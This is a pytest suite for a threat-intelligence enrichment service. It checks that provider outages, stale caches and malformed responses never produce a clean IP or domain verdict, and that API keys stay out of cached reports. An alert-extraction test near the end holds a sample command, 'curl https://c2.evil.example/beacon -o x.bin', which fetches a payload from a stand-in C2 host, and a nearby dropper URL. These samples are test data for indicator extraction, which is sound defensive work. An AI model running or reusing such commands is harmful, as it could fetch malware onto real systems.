"""SentinelX/OSINT provenance, freshness and provider-failure regressions.

Rules under test:
- missing data or a failed/rate-limited/unconfigured provider never yields a
  clean ("known") verdict;
- positive evidence from an available provider still fires even when another
  provider fails (conflicts are recorded);
- verdicts carry provenance, coverage, freshness and degraded flags;
- provider exception text/URLs never leak API keys into cached reports.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
import uuid

import pytest

from app.database.models import IPReputation, OSINTReport
from app.services import osint_service, sentinelx


def _ip_report(vt=None, abuse=None, shodan=None, fetched_at=None):
    return {
        "target": "198.51.100.10",
        "fetched_at": fetched_at or datetime.now(timezone.utc).isoformat(),
        "sources": {
            "virustotal": vt if vt is not None else {
                "malicious": 0, "suspicious": 0, "harmless": 12, "undetected": 2,
            },
            "abuseipdb": abuse if abuse is not None else {"abuseConfidenceScore": 0},
            "shodan": shodan if shodan is not None else {"country": "NL", "org": "Example"},
        },
    }


def _domain_report(vt=None, fetched_at=None):
    return {
        "target": "example.com",
        "fetched_at": fetched_at or datetime.now(timezone.utc).isoformat(),
        "sources": {
            "dns": {"error": "resolve_failed"},
            "virustotal": vt if vt is not None else {
                "malicious": 0, "suspicious": 0, "harmless": 10, "undetected": 6,
            },
        },
    }


def test_complete_fresh_clean_is_known_with_full_provenance():
    v = sentinelx.evaluate_ip_report("198.51.100.10", _ip_report())
    assert v["label"] == "known" and v["confidence"] == 0
    assert v["coverage"]["complete"] is True
    assert v["coverage"]["responded"] == ["virustotal", "abuseipdb"]
    assert v["provenance"]["providers"] == {
        "virustotal": "ok", "abuseipdb": "ok", "shodan": "ok",
    }
    assert v["provenance"]["origin"] == "live"
    assert v["freshness"]["age_seconds"] is not None
    assert v["freshness"]["age_seconds"] < 60 and v["freshness"]["stale"] is False
    assert v["degraded"] is False
    assert v["conflicts"] == []


@pytest.mark.parametrize("missing_source", ["virustotal", "abuseipdb"])
def test_provider_down_or_missing_never_becomes_clean(missing_source):
    data = _ip_report()
    data["sources"][missing_source] = {"error": "provider_error", "status": 503}
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "unknown" and v["confidence"] == 0
    assert v["coverage"]["complete"] is False
    assert missing_source in v["coverage"]["missing"]
    assert v["degraded"] is True
    assert v["provenance"]["providers"][missing_source] == "provider_error"


def test_not_configured_and_rate_limited_are_not_clean():
    data = _ip_report(
        vt={"error": "api_key_not_configured"},
        abuse={"error": "rate_limited", "status": 429},
        shodan={"error": "auth_error", "status": 401},
    )
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "unknown" and v["source"] == "none"
    assert v["coverage"]["complete"] is False
    assert v["degraded"] is True
    assert v["provenance"]["providers"] == {
        "virustotal": "api_key_not_configured",
        "abuseipdb": "rate_limited",
        "shodan": "auth_error",
    }


def test_positive_evidence_still_fires_when_other_provider_down_and_conflict_recorded():
    data = _ip_report(
        vt={"malicious": 15, "suspicious": 0, "harmless": 3, "undetected": 2},
        abuse={"error": "exception", "exception": "TimeoutError"},
    )
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "malicious" and v["confidence"] == 75
    assert v["coverage"]["complete"] is False and v["degraded"] is True
    assert v["conflicts"] == []

    conflict = _ip_report(
        vt={"malicious": 12, "suspicious": 0, "harmless": 8, "undetected": 0},
        abuse={"abuseConfidenceScore": 0},
    )
    cv = sentinelx.evaluate_ip_report("198.51.100.10", conflict)
    assert cv["label"] == "malicious"
    assert "virustotal_signal_vs_abuseipdb_clean" in cv["conflicts"]


def test_abuse_only_positive_is_malicious_even_vt_down():
    data = _ip_report(
        vt={"error": "api_key_not_configured"},
        abuse={"abuseConfidenceScore": 80},
    )
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "malicious" and v["confidence"] == 80
    assert v["degraded"] is True


def test_shodan_only_is_context_not_a_clean_verdict():
    data = {"fetched_at": datetime.now(timezone.utc).isoformat(), "sources": {
        "virustotal": {"error": "api_key_not_configured"},
        "abuseipdb": {"error": "api_key_not_configured"},
        "shodan": {"country": "NL", "org": "Example"},
    }}
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "unknown" and v["degraded"] is True


def test_stale_or_expired_data_is_not_clean():
    old = (datetime.now(timezone.utc) - timedelta(days=3)).isoformat()
    data = _ip_report(fetched_at=old)
    data["_cache"] = {"hit": True, "cached_until": old}
    v = sentinelx.evaluate_ip_report("198.51.100.10", data)
    assert v["label"] == "unknown"
    assert v["provenance"]["origin"] == "cache"
    assert v["freshness"]["stale"] is True and v["degraded"] is True


def test_domain_verdict_never_clean_when_vt_down_or_stale():
    down = sentinelx.evaluate_domain_report("evil.example", {
        "fetched_at": datetime.now(timezone.utc).isoformat(),
        "sources": {"dns": {"resolved_ip": "203.0.113.5"},
                    "virustotal": {"error": "rate_limited", "status": 429}},
    })
    assert down["label"] == "unknown" and down["degraded"] is True
    assert down["source"] == "dns"
    assert down["provenance"]["providers"]["virustotal"] == "rate_limited"

    clean = sentinelx.evaluate_domain_report("example.com", _domain_report())
    assert clean["label"] == "known" and clean["coverage"]["complete"] is True
    assert clean["degraded"] is False

    old = (datetime.now(timezone.utc) - timedelta(days=2)).isoformat()
    stale = sentinelx.evaluate_domain_report("example.com", _domain_report(fetched_at=old))
    assert stale["label"] == "unknown" and stale["freshness"]["stale"] is True


@pytest.mark.asyncio
async def test_domain_without_provider_key_and_dns_failure_stays_unknown(monkeypatch):
    async def no_key(db, name):
        return ""

    def dns_failure(host):
        raise OSError("dns unavailable in offline test")

    monkeypatch.setattr(osint_service, "_provider_key", no_key)
    monkeypatch.setattr("socket.gethostbyname", dns_failure)

    data = await osint_service.fetch_domain_info("evil.example")
    assert data["sources"]["dns"]["error"] == "resolve_failed"
    assert data["sources"]["virustotal"] == {"error": "api_key_not_configured"}
    assert data["provider_status"] == {
        "dns": "resolve_failed",
        "virustotal": "api_key_not_configured",
    }
    verdict = sentinelx.evaluate_domain_report("evil.example", data)
    assert verdict["label"] == "unknown"
    assert verdict["degraded"] is True
    assert verdict["coverage"]["complete"] is False


def test_malformed_provider_payloads_never_become_clean_or_usable():
    malformed_ip = _ip_report(
        vt={"malicious": "0", "suspicious": -1, "harmless": 10, "undetected": 2},
        abuse={"abuseConfidenceScore": "high"},
        shodan={"country": ""},
    )
    verdict = sentinelx.evaluate_ip_report("198.51.100.10", malformed_ip)
    assert verdict["label"] == "unknown" and verdict["source"] == "none"
    assert verdict["coverage"]["complete"] is False
    assert verdict["coverage"]["responded"] == []
    assert verdict["degraded"] is True
    assert verdict["provenance"]["providers"] == {
        "virustotal": "malformed_response",
        "abuseipdb": "malformed_response",
        "shodan": "malformed_response",
    }
    assert osint_service.usable_provider_data(malformed_ip) is False
    assert osint_service.cache_ttl_for(malformed_ip) == 60

    for abuse in ({"abuseConfidenceScore": True}, {"abuseConfidenceScore": -1},
                  {"abuseConfidenceScore": 150}):
        v = sentinelx.evaluate_ip_report("198.51.100.10", _ip_report(abuse=abuse))
        assert v["label"] == "unknown"
        assert v["provenance"]["providers"]["abuseipdb"] == "malformed_response"

    # Positive control: valid integer counters and in-range score stay usable.
    valid = _ip_report()
    assert osint_service.usable_provider_data(valid) is True
    assert osint_service.cache_ttl_for(valid) > 60
    assert sentinelx.evaluate_ip_report("198.51.100.10", valid)["label"] == "known"

    malformed_domain = _domain_report(
        vt={"malicious": "4", "suspicious": 0, "harmless": 10, "undetected": 6}
    )
    dv = sentinelx.evaluate_domain_report("example.com", malformed_domain)
    assert dv["label"] == "unknown" and dv["degraded"] is True
    assert dv["coverage"]["complete"] is False
    assert dv["provenance"]["providers"]["virustotal"] == "malformed_response"
    assert sentinelx.evaluate_domain_report("example.com", _domain_report())["label"] == "known"


@pytest.mark.asyncio
async def test_lookup_200_malformed_is_explicit_error_and_cached_short(monkeypatch):
    async def key(db, name):
        return "test-key"

    monkeypatch.setattr(osint_service, "_provider_key", key)

    vt_bad = [
        {},
        {"data": {"attributes": {}}},
        {"data": {"attributes": {"last_analysis_stats": {"malicious": "2", "harmless": 3}}}},
        {"data": {"attributes": {"last_analysis_stats": {"malicious": -1, "harmless": 3}}}},
        {"data": "not-a-dict"},
    ]
    for payload in vt_bad:
        out = await osint_service._virustotal_lookup(_FakeClient(_Resp(200, payload)), "1.2.3.4")
        assert out == {"error": "malformed_response"}, payload
        out_domain = await osint_service._virustotal_domain_lookup(
            _FakeClient(_Resp(200, payload)), "example.com"
        )
        assert out_domain == {"error": "malformed_response"}, payload

    for payload in ({}, {"data": {}}, {"data": {"abuseConfidenceScore": "80"}},
                    {"data": {"abuseConfidenceScore": 101}},
                    {"data": {"abuseConfidenceScore": 80, "totalReports": "5"}}):
        out = await osint_service._abuseipdb_lookup(_FakeClient(_Resp(200, payload)), "1.2.3.4")
        assert out == {"error": "malformed_response"}, payload

    for payload in ({}, [], {"country_name": "", "org": None}):
        out = await osint_service._shodan_lookup(_FakeClient(_Resp(200, payload)), "1.2.3.4")
        assert out == {"error": "malformed_response"}, payload

    report = {
        "target": "198.51.100.10",
        "fetched_at": datetime.now(timezone.utc).isoformat(),
        "sources": {
            "virustotal": {"error": "malformed_response"},
            "abuseipdb": {"error": "malformed_response"},
            "shodan": {"error": "malformed_response"},
        },
        "provider_status": {
            "virustotal": "malformed_response",
            "abuseipdb": "malformed_response",
            "shodan": "malformed_response",
        },
    }
    assert osint_service.usable_provider_data(report) is False
    assert osint_service.cache_ttl_for(report) == 60
    verdict = sentinelx.evaluate_ip_report("198.51.100.10", report)
    assert verdict["label"] == "unknown" and verdict["degraded"] is True

    # Positive control: valid provider payloads still parse and cache normally.
    vt_ok = await osint_service._virustotal_lookup(_FakeClient(_Resp(200, {
        "data": {"attributes": {"last_analysis_stats": {
            "malicious": 0, "suspicious": 0, "harmless": 10, "undetected": 2,
        }}},
    })), "1.2.3.4")
    assert vt_ok["harmless"] == 10
    abuse_ok = await osint_service._abuseipdb_lookup(
        _FakeClient(_Resp(200, {"data": {"abuseConfidenceScore": 0, "totalReports": 0}})),
        "1.2.3.4",
    )
    assert abuse_ok["abuseConfidenceScore"] == 0
    shodan_ok = await osint_service._shodan_lookup(
        _FakeClient(_Resp(200, {"country_name": "Netherlands", "org": "Example"})),
        "1.2.3.4",
    )
    assert shodan_ok["country"] == "Netherlands"


@pytest.mark.asyncio
async def test_provider_rate_limit_is_single_attempt_no_automatic_retry(monkeypatch):
    async def key(db, name):
        return "test-key"

    monkeypatch.setattr(osint_service, "_provider_key", key)
    client = _FakeClient(_Resp(429, {}))
    out = await osint_service._abuseipdb_lookup(client, "1.2.3.4")
    assert out == {"error": "rate_limited", "status": 429}
    assert len(client.calls) == 1

    # Timeout is explicitly classified, attempted once, and never leaks the key.
    timeout_client = _FakeClient(exc=TimeoutError("timeout for test-key"))
    out = await osint_service._virustotal_lookup(timeout_client, "1.2.3.4")
    assert out == {"error": "exception", "exception": "TimeoutError"}
    assert len(timeout_client.calls) == 1
    assert "test-key" not in str(out)


class _Resp:
    def __init__(self, status_code=200, data=None):
        self.status_code = status_code
        self._data = {} if data is None else data

    def json(self):
        return self._data


class _FakeClient:
    def __init__(self, response=None, exc=None):
        self.response = response
        self.exc = exc
        self.calls = []

    async def get(self, url, **kwargs):
        self.calls.append((url, kwargs))
        if self.exc:
            raise self.exc
        return self.response


@pytest.mark.asyncio
async def test_provider_errors_are_classified_and_never_leak_api_key(monkeypatch):
    async def key(db, name):
        return "SUPER-SECRET-KEY-123"

    monkeypatch.setattr(osint_service, "_provider_key", key)
    secret = "SUPER-SECRET-KEY-123"

    failing = _FakeClient(exc=RuntimeError(f"boom https://api.shodan.io/shodan/host/1.2.3.4?key={secret}"))
    out = await osint_service._shodan_lookup(failing, "1.2.3.4")
    assert out == {"error": "exception", "exception": "RuntimeError"}
    assert secret not in str(out)

    for status, code in ((429, "rate_limited"), (401, "auth_error"), (403, "auth_error"),
                         (404, "not_found"), (500, "provider_error")):
        out = await osint_service._abuseipdb_lookup(_FakeClient(_Resp(status)), "1.2.3.4")
        assert out == {"error": code, "status": status}

    out = await osint_service._virustotal_lookup(_FakeClient(_Resp(200, {"data": {"attributes": {
        "last_analysis_stats": {"malicious": 2, "suspicious": 1, "harmless": 8, "undetected": 1},
    }}})), "1.2.3.4")
    assert out["malicious"] == 2 and secret not in str(out)


@pytest.mark.asyncio
async def test_fetch_rejects_invalid_inputs_without_provider_calls(monkeypatch):
    class _BoomClient:
        def __init__(self, *a, **kw):
            raise AssertionError("httpx client must not be created for invalid input")

    monkeypatch.setattr(osint_service.httpx, "AsyncClient", _BoomClient)
    assert (await osint_service.fetch_ip_info("not-an-ip"))["error"] == "invalid_ip"
    assert (await osint_service.fetch_domain_info("bad/../domain"))["error"] == "invalid_domain"


@pytest.mark.asyncio
async def test_cached_report_metadata_marks_origin_cache(db_session):
    ip = f"198.51.100.{uuid.uuid4().int % 200 + 1}"
    data = _ip_report()
    await sentinelx.save_cached_report(db_session, "ip", ip, data)
    await db_session.commit()
    loaded = await sentinelx.get_cached_report(db_session, "ip", ip)
    assert loaded["_cache"]["hit"] is True
    verdict = sentinelx.evaluate_ip_report(ip, loaded)
    assert verdict["provenance"]["origin"] == "cache"
    assert verdict["provenance"]["cache_hit"] is True
    assert verdict["provenance"]["cached_until"] is not None


@pytest.mark.asyncio
async def test_enrichment_provider_down_does_not_store_reputation_or_long_cache(db_session, monkeypatch):
    ip = f"203.0.113.{uuid.uuid4().int % 200 + 1}"

    async def all_down(target, db=None):
        return {"target": target, "fetched_at": datetime.now(timezone.utc).isoformat(), "sources": {
            "virustotal": {"error": "api_key_not_configured"},
            "abuseipdb": {"error": "rate_limited", "status": 429},
            "shodan": {"error": "auth_error", "status": 401},
        }}

    monkeypatch.setattr(sentinelx, "fetch_ip_info", all_down)
    verdict, data = await sentinelx.enrich_ip(db_session, ip, fetch_missing=True)
    await db_session.commit()
    assert verdict["label"] == "unknown" and verdict["degraded"] is True
    rep = (await db_session.execute(
        IPReputation.__table__.select().where(IPReputation.ip_address == ip)
    )).first()
    assert rep is None
    rec = (await db_session.execute(
        OSINTReport.__table__.select().where(OSINTReport.query == ip)
    )).first()
    assert rec is not None
    remaining = (rec.cached_until - datetime.now(timezone.utc)).total_seconds()
    assert remaining <= 120


@pytest.mark.asyncio
async def test_partial_clean_is_short_cached_and_does_not_erase_known_bad(db_session, monkeypatch):
    ip = f"203.0.113.{uuid.uuid4().int % 200 + 1}"
    db_session.add(IPReputation(
        ip_address=ip, label="malicious", confidence=90, source="seed",
        details={"original": "proof"},
    ))
    await db_session.commit()

    async def partial(target, db=None):
        return {"target": target, "fetched_at": datetime.now(timezone.utc).isoformat(), "sources": {
            "virustotal": {"malicious": 0, "suspicious": 0, "harmless": 10, "undetected": 2},
            "abuseipdb": {"error": "rate_limited", "status": 429},
            "shodan": {"country": "NL", "org": "Example"},
        }}

    monkeypatch.setattr(sentinelx, "fetch_ip_info", partial)
    verdict, _ = await sentinelx.enrich_ip(db_session, ip, fetch_missing=True)
    await db_session.commit()
    assert verdict["label"] == "unknown" and verdict["coverage"]["complete"] is False
    rep = (await db_session.execute(
        IPReputation.__table__.select().where(IPReputation.ip_address == ip)
    )).first()
    assert rep.label == "malicious" and rep.confidence == 90
    assert rep.details == {"original": "proof"}
    rec = (await db_session.execute(
        OSINTReport.__table__.select().where(OSINTReport.query == ip)
    )).first()
    remaining = (rec.cached_until - datetime.now(timezone.utc)).total_seconds()
    assert remaining <= 360


@pytest.mark.asyncio
async def test_partial_malicious_does_not_erase_existing_proof_details(db_session, monkeypatch):
    ip = f"203.0.113.{uuid.uuid4().int % 200 + 1}"
    db_session.add(IPReputation(
        ip_address=ip, label="malicious", confidence=90, source="seed",
        details={"original": "proof"},
    ))
    await db_session.commit()

    async def partial_malicious(target, db=None):
        return {"target": target, "fetched_at": datetime.now(timezone.utc).isoformat(), "sources": {
            "virustotal": {"malicious": 5, "suspicious": 0, "harmless": 3, "undetected": 2},
            "abuseipdb": {"error": "rate_limited", "status": 429},
            "shodan": {"country": "NL", "org": "Example"},
        }}

    monkeypatch.setattr(sentinelx, "fetch_ip_info", partial_malicious)
    verdict, _ = await sentinelx.enrich_ip(db_session, ip, fetch_missing=True)
    await db_session.commit()
    assert verdict["label"] == "malicious" and verdict["degraded"] is True
    rep = (await db_session.execute(
        IPReputation.__table__.select().where(IPReputation.ip_address == ip)
    )).first()
    assert rep.label == "malicious" and rep.confidence == 90
    assert rep.details == {"original": "proof"}


def test_detailed_alert_extraction_tracks_fields_urls_hashes_and_cmdline():
    from app.database.models import Alert

    digest = "a" * 64
    alert = Alert(
        agent_id="00000000-0000-0000-0000-000000000001",
        severity="HIGH",
        process_name="curl.exe",
        event_type="PROCESS_CREATED",
        description="connection to 45.33.32.157 and https://evil-domain.example/dropper",
        process_path=r"C:\Temp\curl.exe",
        evidence={
            "process": {
                "cmdline": "curl https://c2.evil.example/beacon -o x.bin",
                "pid": 4242,
            },
            "urls": ["https://url-only.example/beacon"],
            "artifact": {"sha256": digest, "name": "x.bin"},
            "dns_qname": "c2.evil.example",
            "src_ip": "10.0.0.5",
        },
    )
    detailed = sentinelx.extract_alert_indicators_detailed(alert)
    assert "45.33.32.157" in detailed["ips"]
    assert "10.0.0.5" not in detailed["ips"]
    assert "evil-domain.example" in detailed["domains"]
    assert "c2.evil.example" in detailed["domains"]
    assert "url-only.example" in detailed["domains"]
    assert "https://url-only.example/beacon" in detailed["urls"]
    assert digest in detailed["hashes"]
    assert detailed["field_sources"]["ips"]["45.33.32.157"] == ["description"]
    assert detailed["field_sources"]["domains"]["url-only.example"] == ["evidence.urls[0]"]
    assert detailed["field_sources"]["domains"]["c2.evil.example"] == [
        "evidence.dns_qname", "evidence.process.cmdline",
    ]
    assert detailed["field_sources"]["hashes"][digest] == ["evidence.artifact.sha256"]
    assert "evidence.process.cmdline" in detailed["indicator_fields"]
    assert detailed["source_command_line"].startswith("curl https://c2.evil.example")
    ips, domains = sentinelx.extract_alert_indicators(alert)
    assert ips == detailed["ips"] and domains == detailed["domains"]


def test_flow_extraction_scans_dns_answers_url_and_host_fields():
    data = {
        "dst_ip": "45.33.32.160",
        "src_ip": "10.0.0.7",
        "dns_qname": "c2.example",
        "dns_answers": ["cdn.example", "10.1.1.1", "*.bad.example"],
        "http_host": "Host.Evil.Example.",
        "sni": "tls.example",
        "url": "https://urlhost.example/path",
    }
    indicators = sentinelx.extract_flow_indicators(data)
    domains = {value for kind, value, _ in indicators if kind == "domain"}
    assert {"c2.example", "cdn.example", "bad.example", "host.evil.example",
            "tls.example", "urlhost.example"} <= domains
    assert all(not value.endswith(".local") for value in domains)
    assert ("ip", "45.33.32.160", "dst") in indicators
    assert ("ip", "10.0.0.7", "src") not in indicators
